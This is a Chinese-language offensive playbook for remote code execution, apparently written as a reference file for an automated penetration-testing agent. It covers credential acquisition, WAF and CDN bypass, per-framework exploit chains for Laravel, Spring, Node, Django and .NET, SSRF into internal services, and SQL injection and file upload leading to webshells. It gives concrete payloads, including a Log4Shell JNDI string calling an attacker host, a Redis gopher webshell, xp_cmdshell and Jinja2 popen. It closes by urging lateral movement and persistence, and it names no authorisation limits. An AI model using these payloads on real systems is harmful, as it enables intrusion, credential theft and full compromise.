# REF_RCE — RCE 猎杀执行方法论

> **这个文件不是哲学讲座——是作战手册。每一节都是可执行的步骤。**
> **核心认知：RCE 极少一步到位。它是多步链条的终点——你的工作是找到链条的每一环并把它们串联起来。**

---

## 🔴 Phase 0: 认证优先策略（RCE 的前提条件）

> ⚠️ **这是整个 RCE 猎杀中最被忽视、最关键的一步。**
> ⚠️ **现代 Web 应用的未认证攻击面（CDN/WAF 后面）极度硬化。RCE 几乎总是从认证后的攻击面来的。**
> ⚠️ **在未认证面碰壁后直接放弃 RCE = 你只试了 10% 的攻击面就宣布失败。**

### 为什么认证是 RCE 的前提

```
未认证攻击面                    认证后攻击面
├─ CDN/WAF 全覆盖              ├─ WAF 规则覆盖不完全（内部 API 路径）
├─ 只暴露登录/注册/公开页面      ├─ 文件上传/管理面板/数据导入导出
├─ 端点少（10-20 个）           ├─ 端点多（100+ 个）
├─ 输入验证严格                 ├─ 内部功能验证松散（"已登录=可信"）
└─ 几乎不可能直接 RCE           └─ RCE 路径显著增多
```

### 获取认证的 5 条路径（按成本从低到高）

| # | 路径 | 具体操作 | 成功率 |
|---|------|---------|--------|
| **1** | **注册合法账号** | 目标有注册功能？用测试邮箱注册。没有公开注册？找邀请码/推荐链接 | 高（如果有注册） |
| **2** | **APK/前端提取凭据** | 反编译 APK → 搜索 `password`/`secret`/`token`/`api_key` → 硬编码的测试/调试账号。前端 JS 中搜索同样的关键词 | 中 |
| **3** | **默认/弱凭据** | 管理面板 `admin/admin`、`admin/password`、`admin/123456`、产品默认密码（查产品文档）。staging 环境常用 `test/test`、`demo/demo` | 中 |
| **4** | **凭据泄露复用** | findings_board 中有已发现的凭据？.git 暴露中的历史提交？S3/公开存储中的配置文件？debug 信息中的数据库密码？ | 中 |
| **5** | **认证绕过** | JWT `alg:none`/弱密钥、路径穿越绕过 ACL（`/admin;.css`、`/admin%2f../admin`）、响应篡改、直接访问内部路径 | 低-中 |

### 拿到认证后立刻做的 5 件事

```
1. 遍历所有认证后端点 — 不是随便试几个，是用抓包工具记录 APP/Web 的完整功能流，提取所有端点
2. 找文件操作功能 — 上传头像/文档/导入CSV/导出报告/模板编辑 → 每个都是 RCE 候选入口
3. 找渲染/生成功能 — PDF 生成/邮件模板/报告生成/预览功能 → SSTI/SSRF 候选入口
4. 找管理功能 — 用户管理/系统配置/日志查看/数据库管理 → 高权限操作
5. 测试权限边界 — 普通用户 token 访问管理端点 → 垂直越权直达高权限功能
```

---

## 🔴 Phase 1: 绕过边界防御（到达真实后端）

> ⚠️ **"WAF 拦截了 → 目标安全" 是最常见的虚假结论。WAF 保护的是 CDN 边缘，不是应用本身。**

### 源站 IP 发现（绕过 CDN 直连后端）

| # | 方法 | 具体操作 | 工具 |
|---|------|---------|------|
| 1 | **DNS 历史记录** | 目标上 CDN 之前的 A 记录就是源站 IP | SecurityTrails / ViewDNS / 完美 DNS 历史 |
| 2 | **证书透明度** | 搜索目标域名的所有 SSL 证书，证书中可能包含源站 IP 或内部域名 | crt.sh / Censys |
| 3 | **邮件头** | 发送密码重置/注册验证邮件 → 查看 `Received:` 头中的源站 IP | 手动触发邮件功能 |
| 4 | **旁站/子域名** | `staging.target.com`、`dev.target.com`、`api-internal.target.com` 可能直连源站 | 侦察兵已发现的子域名列表 |
| 5 | **全网扫描匹配** | Censys/Shodan 搜索目标的 SSL 证书指纹/HTTP 响应特征，找到非 CDN IP | Censys / Shodan |
| 6 | **泄露的配置** | `.env`、`config.js`、APK 中的 API base URL 可能指向源站 | 侦察阶段发现 |
| 7 | **XML-RPC/Webhook** | 触发目标向你的服务器发请求（注册回调/Webhook/SSRF），看来源 IP | 自建 HTTP listener |

### 发现源站后的验证

```bash
# 1. 直接用 IP 访问（Host 头设为域名）
curl -H "Host: target.com" https://SOURCE_IP/ -k

# 2. 确认绕过了 WAF（之前被拦的 payload 现在能到达后端吗？）
curl -H "Host: target.com" "https://SOURCE_IP/api/test?id=1'+OR+1=1--" -k

# 3. 如果成功 → 后续所有攻击都走源站 IP，彻底绕过 WAF
```

### WAF 规则分析与针对性绕过

> ⚠️ **WAF 绕过不是随机试 payload——是先分析拦截规则，再构造针对性绕过。**

**第一步：识别 WAF 拦截的具体模式**

```bash
# 逐步添加危险字符，确定哪个触发了 WAF
curl "https://target/api?q=normal"          # 200 ← 基线
curl "https://target/api?q=select"          # 200 or 403?
curl "https://target/api?q=union"           # 200 or 403?
curl "https://target/api?q=union+select"    # 403 ← WAF 拦截的是组合关键字
curl "https://target/api?q='--"             # 403 ← 还是单引号+注释?
```

**第二步：针对性绕过（基于识别的规则）**

| 拦截的模式 | 绕过方法 | 示例 |
|-----------|---------|------|
| 关键字匹配 (`union select`) | 内联注释/大小写/编码 | `un/*!50000ion*/+sel%65ct` |
| 单引号 (`'`) | 宽字节/编码/无引号注入 | `%bf%27` (GBK) / 整数型无需引号 |
| 空格 | 替代空白符 | `/**/` / `%09` / `%0a` / `+` / `()` |
| `<script>` | 事件属性/编码/分拆 | `<img onerror=alert(1)>` / `<svg/onload=...>` |
| `../` (路径穿越) | 双重编码/Unicode | `..%252f` / `%c0%ae%c0%ae/` / `..;/` |
| Content-Type 检查 | 换类型 | `multipart/form-data` / `text/xml` / 去掉 CT |

**第三步：协议级绕过（规则无法覆盖的层面）**

| 绕过维度 | 方法 | 原理 |
|---------|------|------|
| **分块传输** | `Transfer-Encoding: chunked` 分拆 payload | WAF 可能不重组分块 |
| **HTTP/2 降级** | 强制 HTTP/1.1 | 部分 WAF 对 HTTP/2 处理不同 |
| **请求走私** | CL-TE / TE-CL 差异 | 前端代理和后端对请求边界理解不同 |
| **JSON 嵌套** | 深层嵌套 JSON 绕过正则 | `{"a":{"b":{"c":"' OR 1=1--"}}}` |
| **HPP 参数污染** | 同名参数多次传递 | `?id=1&id=2'+OR+1=1--` 后端取哪个？ |
| **非标准方法** | `PATCH` / `OPTIONS` 可能跳过 WAF 规则 | WAF 只检查 GET/POST |
| **多 Content-Type** | 同时发送多种格式的 body | WAF 解析一种，后端解析另一种 |

**Cloudflare 专项绕过策略：**
- Cloudflare WAF 主要检测 URL 和 body，对 Cookie/Referer/自定义 Header 中的 payload 检测较弱 → 注入点在 Header 时优先利用
- Cloudflare 的 IP 信任列表：如果源站直接暴露，添加到 `/etc/hosts` 绕过
- Cloudflare Workers：自定义 Worker 可能引入新的攻击面
- 旧版 WAF 规则：切换 User-Agent 为搜索引擎爬虫可能触发不同规则集

---

## 🔴 Phase 2: 框架专用 RCE 链条 Playbook

> ⚠️ **不同框架有完全不同的 RCE 路径。识别技术栈后，必须按对应框架的完整路径矩阵逐条推进。**
> ⚠️ **不是试了一个 CVE 路径 404 就放弃——每个框架至少有 5-10 条独立的 RCE 路径。**

### Laravel / PHP

| # | 路径 | 具体步骤 | 前提条件 |
|---|------|---------|---------|
| L1 | **Debug + Ignition RCE** | `/_ignition/execute-solution` → CVE-2021-3129 | debug=true + Ignition ≤2.5.1 |
| L2 | **Debug → 信息收集 → 其他链** | 错误页泄露：Laravel 版本、PHP 版本、文件路径、Composer 包列表 → 逐个包查 CVE | debug=true |
| L3 | **.env 泄露 → DB → RCE** | `.env` 泄露 DB 密码 → 连接数据库 → `INTO OUTFILE` / UDF → webshell | .env 可访问 + DB 外连 |
| L4 | **Telescope 未认证** | `/telescope` → 查看所有请求/日志/异常/缓存 → 提取 session/token/密码 | laravel/telescope 安装 + 未配置认证 |
| L5 | **Horizon 未认证** | `/horizon` → Redis 队列管理 → 队列任务注入 → 反序列化 RCE | laravel/horizon 安装 + 未配置认证 |
| L6 | **Log Viewer 未认证** | `/log-viewer` / `/logs` → 日志中可能含有明文密码/token | log-viewer 包 + 未认证 |
| L7 | **PHP 反序列化** | Cookie/Session/队列消息中的 `O:` 格式 → phpggc 生成 payload | 有可控反序列化入口 |
| L8 | **Blade SSTI** | 用户输入被 `{!! $input !!}` 渲染 → 注入 Blade 模板语法 | 不安全的 Blade 使用 |
| L9 | **文件上传 → Webshell** | 上传 `.php`/`.phtml`/`.phar`/`.php.jpg` → 访问执行 | 有上传功能 + 路径可达 |
| L10 | **LFI → 日志注入 → RCE** | 路径穿越读文件 + User-Agent 注入 PHP 代码到日志 → 包含日志文件 → RCE | 有 LFI + 日志写入可控 |
| L11 | **Composer 依赖 CVE** | 从 debug 信息/composer.lock 提取包版本 → 逐个查 CVE → 利用 | debug 泄露或文件可读 |
| L12 | **phpinfo() + LFI** | phpinfo 泄露临时文件路径 → 竞态条件上传+包含 | phpinfo 可访问 + LFI |
| L13 | **Session 文件包含** | 注入 PHP 代码到 session 数据 → LFI 包含 `/tmp/sess_XXXX` → RCE | LFI + session 存储为文件 |

**Laravel 版本专项（从 debug 错误页提取版本后查这个表）：**

```
Laravel 5.x: Ignition 可能存在 / debug 路由更松 / 旧版 Blade 注入
Laravel 6-7: Ignition CVE-2021-3129 / Telescope/Horizon 默认路由
Laravel 8+:  Ignition 升级但可能有旧版依赖 / Sanctum/Fortify 认证弱点
Laravel 9+:  Vite 集成可能暴露 `.env` / 新的队列系统
Laravel 10+: 较新但 debug 模式仍常开 / Livewire 组件可能有注入
```

### Spring Boot / Java

| # | 路径 | 具体步骤 | 前提条件 |
|---|------|---------|---------|
| S1 | **Actuator → heapdump → 凭据** | `/actuator/heapdump` 下载 → Eclipse MAT 分析 → 搜索 `password`/`secret`/`key` → 用凭据登录 → RCE | Actuator 暴露 |
| S2 | **Actuator → env → 凭据** | `/actuator/env` 泄露部分 mask 的密码 → 用 heapdump 获取完整值 | Actuator 暴露 |
| S3 | **Jolokia → MBean → RCE** | `/actuator/jolokia` → `reloadByURL` 加载远程 XML → RCE | Jolokia 暴露 |
| S4 | **SpEL 注入** | 用户输入进入 Spring Expression Language 解析 → `T(java.lang.Runtime).exec()` | 有 SpEL 注入点 |
| S5 | **反序列化** | `rememberMe` cookie (Shiro) / `rO0AB` base64 → ysoserial gadget → RCE | 有反序列化入口 |
| S6 | **Spring4Shell** | CVE-2022-22965: `class.module.classLoader` → 修改 Tomcat 日志路径 → webshell | Spring+JDK9++Tomcat |
| S7 | **Thymeleaf SSTI** | `__${expression}__::` 格式在 URL/参数中 → 代码执行 | Thymeleaf 模板引擎 |
| S8 | **H2 Console** | `/h2-console` 未认证 → `CALL SHELLEXEC('cmd')` 或 `CREATE ALIAS` | H2 数据库 + console 暴露 |
| S9 | **Log4Shell** | CVE-2021-44228: `${jndi:ldap://attacker/a}` 注入到所有输入点 | Log4j2 < 2.17 |
| S10 | **Gateway SSRF** | Spring Cloud Gateway CVE-2022-22947: SpEL 注入 → RCE | Gateway 版本受影响 |

**⚠️ Actuator 验证铁律：** `/actuator/env` 返回 JSON 且包含 `"beans"/"env"/"health"` 等键 = 真实 Actuator。返回 HTML = Catch-All 路由，不是 Actuator。

### Node.js / Express / Next.js

| # | 路径 | 具体步骤 | 前提条件 |
|---|------|---------|---------|
| N1 | **原型链污染 → RCE** | JSON merge/deep-copy 中 `{"__proto__":{"shell":"/proc/self/exe","NODE_OPTIONS":"--require /proc/self/environ"}}` | 有 JSON merge 逻辑 |
| N2 | **SSTI (EJS/Pug/Nunjucks)** | `#{7*7}` / `<%=7*7%>` / `{{constructor.constructor('return this')()}}` → 确认引擎 → RCE | 用户输入进入模板渲染 |
| N3 | **child_process 注入** | 用户输入拼接到 `exec()`/`spawn()` 命令中 → `; id` / `$(id)` / `` `id` `` | 有命令执行功能 |
| N4 | **node-serialize RCE** | `_$$ND_FUNC$$_` 格式 → 反序列化时执行任意 JS | node-serialize 包 |
| N5 | **Next.js SSRF** | `_next/image?url=http://internal/` → 图片代理 SSRF → 内网扫描 → 内部服务 RCE | Next.js 图片优化开启 |
| N6 | **GraphQL 深度利用** | 自省 → 找 mutation → 文件上传/命令执行/数据库操作 mutation | GraphQL 端点暴露 |
| N7 | **package.json 暴露** | 访问 `/package.json` → 依赖列表 → 逐个查 CVE → 利用 | 文件可访问 |
| N8 | **env 变量泄露** | `.env` / `process.env` 在客户端 JS 中（Next.js `NEXT_PUBLIC_*`）、debug 输出 | 配置错误 |

### Python / Django / Flask

| # | 路径 | 具体步骤 | 前提条件 |
|---|------|---------|---------|
| P1 | **Werkzeug Debug Console** | `/console` → PIN 码计算（需要 MAC 地址+机器 ID）→ 交互式 Python Shell | debug=true |
| P2 | **Jinja2 SSTI** | `{{7*7}}` → 确认 → `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` | 用户输入进入 Jinja2 |
| P3 | **Pickle 反序列化** | Cookie/Session/Redis 中的 pickle 数据 → `__reduce__` 执行任意代码 | pickle.loads 入口 |
| P4 | **Django 管理后台** | `/admin/` 弱口令 → 模型编辑 → 文件上传 → 代码执行 | Django admin 暴露 |
| P5 | **Django Debug** | `DEBUG=True` → 完整栈信息+设置+SQL → 凭据提取 → 其他链 | DEBUG=True |
| P6 | **WSGI 文件读取** | `..%2f..%2f..%2fetc/passwd` → Gunicorn/uWSGI 配置 → 内部路径 | 路径穿越 |
| P7 | **ReDoS → 日志注入** | 正则 DoS → 触发错误日志 → 日志中注入代码 → LFI 包含 | 正则缺陷 + LFI |

### .NET / ASP.NET

| # | 路径 | 具体步骤 | 前提条件 |
|---|------|---------|---------|
| D1 | **ViewState 反序列化** | `__VIEWSTATE` 参数 + 已知 MachineKey → ysoserial.net → RCE | MachineKey 泄露或默认 |
| D2 | **Telerik UI RCE** | CVE-2019-18935: 反序列化 → 上传 webshell | Telerik 版本受影响 |
| D3 | **IIS 短文件名** | `~1` 枚举 → 发现隐藏文件/目录 → 进一步利用 | IIS |
| D4 | **web.config 泄露** | 路径穿越 → `web.config` → connectionStrings → DB 密码 → RCE | LFI/信息泄露 |
| D5 | **Exchange ProxyShell** | CVE-2021-34473 + CVE-2021-34523 + CVE-2021-31207 → SYSTEM RCE | Exchange 暴露 |

---

## 🔴 Phase 3: 链条构建决策树

> ⚠️ **每个发现都不是终点——是 RCE 链条的潜在环节。下面的决策树告诉你：看到什么发现 → 往 RCE 方向怎么走。**

### 从当前发现到 RCE 的最短路径

```
你发现了什么？
│
├─ 信息泄露（版本号/路径/配置）
│   ├─ 框架版本 → Phase 2 对应框架 playbook → 逐条尝试
│   ├─ 文件路径 → LFI/路径穿越 → 读敏感文件 → 凭据 → DB/SSH → RCE
│   ├─ 数据库信息 → 外连测试 → SQL 写文件/UDF → RCE
│   └─ Composer/package.json → 依赖版本 → CVE 匹配 → 利用
│
├─ 凭据泄露（密码/Token/API Key）
│   ├─ DB 凭据 → 外连 → SQL 写文件 → webshell → RCE
│   ├─ 管理面板凭据 → 登录 → 文件管理/模板编辑/插件安装 → RCE
│   ├─ SSH/RDP 凭据 → 直接登录 → RCE（最短路径）
│   ├─ AWS/Cloud 凭据 → Lambda/Cloud Functions → RCE
│   └─ API Token → 认证后端点 → Phase 0 的认证后攻击面
│
├─ SSRF
│   ├─ 能访问 169.254.169.254？→ 云凭据 → Phase 3-凭据路径
│   ├─ 能访问内网？→ 扫描 Redis/ES/MongoDB → 未认证写入 → RCE
│   │   ├─ Redis: `gopher://127.0.0.1:6379/_SET shell "<?php system($_GET[c]);?>"` → crontab/webshell
│   │   ├─ ES: 写入数据 → 结合其他漏洞
│   │   └─ 内网管理面板（Tomcat Manager/Jenkins/Docker API）→ 直接 RCE
│   └─ 只能探测？→ 内网拓扑映射 → 找高价值目标 → 更精确的 SSRF payload
│
├─ SQL 注入
│   ├─ MySQL: `INTO OUTFILE '/var/www/html/shell.php'` → webshell
│   ├─ MySQL: `LOAD_FILE('/etc/passwd')` → 读凭据 → 横向移动
│   ├─ MSSQL: `xp_cmdshell 'whoami'` → 直接 RCE
│   ├─ PostgreSQL: `COPY TO PROGRAM 'id'` → 直接 RCE
│   └─ 任何 DB: 读取用户表 → admin 密码 → 管理面板 → 文件操作 → RCE
│
├─ 文件上传
│   ├─ 扩展名绕过 → webshell → RCE（见 REF_ATTACKS B-5A）
│   ├─ 路径穿越上传 → 控制写入位置 → 写到 web 根目录 → RCE
│   └─ 文件处理触发 → ImageMagick (CVE-2016-3714) / FFmpeg / LibreOffice → RCE
│
├─ 路径穿越/LFI
│   ├─ 读 .env/config → 凭据 → Phase 3-凭据路径
│   ├─ 读 /proc/self/environ → 环境变量中的密钥/密码
│   ├─ 读日志文件 + 日志注入 → 包含日志 → RCE
│   ├─ 读 session 文件 + session 注入 → 包含 session → RCE
│   └─ PHP filter chain → 无需文件写入的 LFI-to-RCE（php://filter/...）
│
├─ SSTI（模板注入）
│   └─ 直接 → RCE（见 REF_ATTACKS B-3B，按引擎选 gadget）
│
├─ 反序列化入口
│   └─ 直接 → RCE（见 REF_ATTACKS B-6，按技术栈选 gadget chain）
│
├─ S3/云存储可写
│   ├─ 上传 webshell → 找 SSRF/LFI 在服务端包含/执行
│   ├─ 上传恶意文件 → 目标处理时触发漏洞（SVG→XXE、图片→ImageMagick）
│   └─ 覆盖现有文件（JS/模板/配置）→ 供应链接管
│
└─ CORS/XSS（通常不直接到 RCE，但可以是链条的一环）
    ├─ XSS → 窃取管理员 session → 管理面板 → 文件操作 → RCE
    └─ 存储型 XSS → 管理员访问触发 → CSRF → 后端操作 → RCE
```

### findings_board 交叉关联（每次新发现后强制执行）

```
新发现 F[new] 产生后，遍历 findings_board：

1. F[new] 是凭据 → 哪些已发现的端点/面板需要认证？→ 立刻尝试
2. F[new] 是 SSRF → 哪些已发现的内网 IP/服务可以到达？→ 立刻打
3. F[new] 是文件读取 → 之前哪些泄露暗示了敏感文件路径？→ 立刻读
4. F[new] 是 SQLi → 之前发现的文件上传路径在哪？→ INTO OUTFILE 写 webshell
5. F[new] 是版本信息 → 之前哪些 CVE 尝试因"版本不确定"而搁置？→ 确认版本后重试
```

---

## 🔴 Phase 4: 通用 RCE 向量深度利用

### SSRF → 内网 → RCE 完整方法论

```
发现 SSRF
  ↓
Step 1: 确认 SSRF 类型
  ├─ 全盲（无响应内容）→ 用时间差/DNS 回调确认 → OOB 利用
  ├─ 半盲（有状态码/长度）→ 端口扫描 → 服务识别
  └─ 全回显（完整响应）→ 最有价值 → 读取内网页面
  ↓
Step 2: 云元数据（最优先）
  AWS:   http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE
  GCP:   http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
         (Header: Metadata-Flavor: Google)
  Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01
         (Header: Metadata: true)
  ↓
Step 3: 内网服务扫描（按 RCE 可能性排序）
  Redis (6379)      → SET+CONFIG SET dir → webshell / crontab 反弹 shell
  Docker API (2375) → POST /containers/create → 挂载宿主机 / 运行任意镜像
  Kubernetes (8443/10250) → kubelet exec → 容器逃逸
  Jenkins (8080)    → /script → Groovy console → RCE
  ES (9200)         → 旧版本 Groovy 脚本执行
  Memcached (11211) → 数据注入（如果被反序列化）
  Consul (8500)     → API 读取配置/密钥
  etcd (2379)       → 读取 K8s secrets
  ↓
Step 4: 绕过（如果直接请求被阻）
  IP 格式变体: 0x7f000001 / 2130706433 / 0177.0.0.1 / [::1]
  DNS 重绑定: 先解析到允许的 IP → TTL=0 → 再解析到内网 IP
  302 重定向: 你控制的 URL 302 到 http://127.0.0.1:6379
  协议走私: gopher:// 直接发送 Redis/SMTP 等协议的原始数据
```

### SQL 注入 → RCE 完整路径

```
确认 SQL 注入
  ↓
Step 1: 确认数据库类型（从错误信息/语法差异/时间函数差异）
  ↓
Step 2: 按数据库类型选择 RCE 路径

MySQL:
  → SELECT ... INTO OUTFILE '/var/www/html/shell.php'  (需要 FILE 权限 + 写入目标在 web 目录)
  → SELECT ... INTO DUMPFILE + UDF 加载 (需要 plugin_dir 可写)
  → 读 /etc/shadow → 破解 → SSH 登录

MSSQL:
  → EXEC xp_cmdshell 'whoami'  (最直接)
  → 如果 xp_cmdshell 被禁: sp_configure 'xp_cmdshell', 1; RECONFIGURE
  → OLE Automation: sp_OACreate 'wscript.shell' → 执行命令
  → CLR Assembly 加载自定义 .NET 代码

PostgreSQL:
  → COPY ... TO PROGRAM 'id'  (9.3+ 直接 RCE)
  → 大对象文件读写: lo_import/lo_export
  → PL/pgSQL 自定义函数: CREATE FUNCTION → system()

Oracle:
  → DBMS_SCHEDULER 执行 OS 命令
  → Java stored procedures (如果 JVM 加载)
  → UTL_FILE 文件读写 → 凭据提取

任何数据库:
  → 读取 admin 密码 hash → hashcat 破解 → 登录管理面板 → 文件操作 → RCE
```

### 文件上传 → RCE 完整突破链

```
发现上传功能
  ↓
Step 1: 确认上传后文件的 URL（能直接访问吗？）
  → 上传正常文件 → 找到 URL → 确认 web 可达
  ↓
Step 2: 尝试执行（按优先级）
  → .php → .phtml → .phar → .php5 → .php7 → .pHP → .php.jpg → .php%00.jpg
  → .asp → .aspx → .ashx → .asmx → .cer
  → .jsp → .jspx → .jspa → .jsw
  → 每次上传后立刻访问 URL 确认是否执行
  ↓
Step 3: 绕过验证（如果被拦）
  → Content-Type 设为 image/png 但内容是 webshell
  → 文件头伪造: GIF89a + PHP代码 / PNG 头 + PHP代码
  → 双扩展名: shell.php.jpg → 某些服务器按第一个扩展名解析
  → .htaccess 上传: AddType application/x-httpd-php .jpg → 然后上传 .jpg 木马
  → web.config 上传: 添加 handler 让任意扩展名执行
  → .user.ini: auto_prepend_file=shell.jpg → PHP 自动包含
  ↓
Step 4: 路径穿越（如果上传到非 web 目录）
  → filename 字段注入: ../../../var/www/html/shell.php
  → 目录参数注入: upload_dir=../../../public
  ↓
Step 5: 竞态条件（如果上传后被删除）
  → 多线程: 一边持续上传，一边持续访问上传 URL
  → 上传 → 立刻访问 → 利用删除前的时间窗口
```

---

## 🔴 Phase 5: RCE 猎杀纪律

### 禁止的行为（每一条都是历史教训）

| 禁止 | 正确做法 |
|------|---------|
| 试了 1 个 CVE 路径 404 就放弃 | 该框架至少还有 5-10 条独立路径，逐条走完 |
| 未认证面碰壁就宣布"目标安全" | Phase 0 拿认证 → 认证后攻击面是 10 倍 |
| WAF 拦了就报告"防护有效" | Phase 1 绕过 WAF → 源站直连 → 规则分析 → 协议级绕过 |
| 发现凭据但"不知道用在哪" | 遍历所有已知端点+服务+面板用这个凭据试 |
| 发现 SSRF 但只试了 HTTP | gopher:// 走 Redis/SMTP → 内网管理面板 → Docker API |
| 发现 SQLi 但只读了数据 | 写文件/UDF/xp_cmdshell → 每种数据库的 RCE 路径都试 |
| 报告"理论上可以 RCE" | 没有实际执行的 RCE 不存在。要么走完链条要么记录阻塞点 |
| 把"发现了漏洞"当成"完成了 RCE 猎杀" | 每个发现都只是链条的一环 → Phase 3 决策树 → 往 RCE 串联 |

### RCE 猎杀完成标准

```
完成 = 以下之一：
  A. 实际拿到了 RCE（curl/PoC 可复现）
  B. 穷尽了所有路径并记录了每条路径的阻塞点（不是试了 3 条就放弃）

"穷尽" 的定义：
  □ Phase 0 认证优先：尝试了所有 5 种获取认证的方法
  □ Phase 1 边界绕过：尝试了源站发现、WAF 分析、协议级绕过
  □ Phase 2 框架专项：对应框架的所有路径都逐条测试
  □ Phase 3 链条构建：findings_board 中的所有发现都尝试了交叉关联
  □ Phase 4 通用向量：SSRF→内网、SQLi→写文件、上传→RCE 都测试了
  □ 每条被阻路径都记录了：路径→测试内容→结果→阻塞原因→已尝试的绕过

  没有走完以上全部 = 没有穷尽 = 不能宣布 RCE 不可达
```

---

## RCE 猎杀心态（精华保留）

**链式思维：** 直接 RCE 是最短路径，但现实中几乎总是**多步链**。一个低危的信息泄露 → 凭据 → 管理面板 → 上传 → RCE。每一步单独看"不严重"，串起来是完全控制。每发现一个问题，回头审视 findings_board 上的所有发现，问**"这个新发现能不能成为某个已有发现的下一步？"**

**功能即漏洞：** 任何"处理"用户内容的功能都值得深入审视——文件处理、报告生成、模板渲染、数据导入。这些功能的底层往往涉及执行逻辑。用户输入如果进入了"解释/执行"环节且没有被严格隔离，就是 RCE 入口。

**耐心：** 大多数 RCE 不是第一小时出现的。它在你对目标有了足够深的理解之后，某个看似无关的线索突然串联起来的那一刻。这种串联不会发生在你跳到下一个目标之后。

**"不可能"几乎不存在——只有"我还没找到路径"。** 问的不是"能不能 RCE"，而是"从哪个角度到 RCE"。真正的死胡同是你穷尽了所有**本质不同的方向**——不是同一种方法的六个变体，而是六种根本不同的方法。

**复杂是朋友。** 系统越复杂——组件越多、交互越复杂——RCE 链条越容易存在。看到复杂架构应该兴奋。

**拿到 shell 不是终点：** 确认身份权限 → 凭据收集（环境变量/配置/历史命令）→ 横向移动 → 提权 → 持久化。
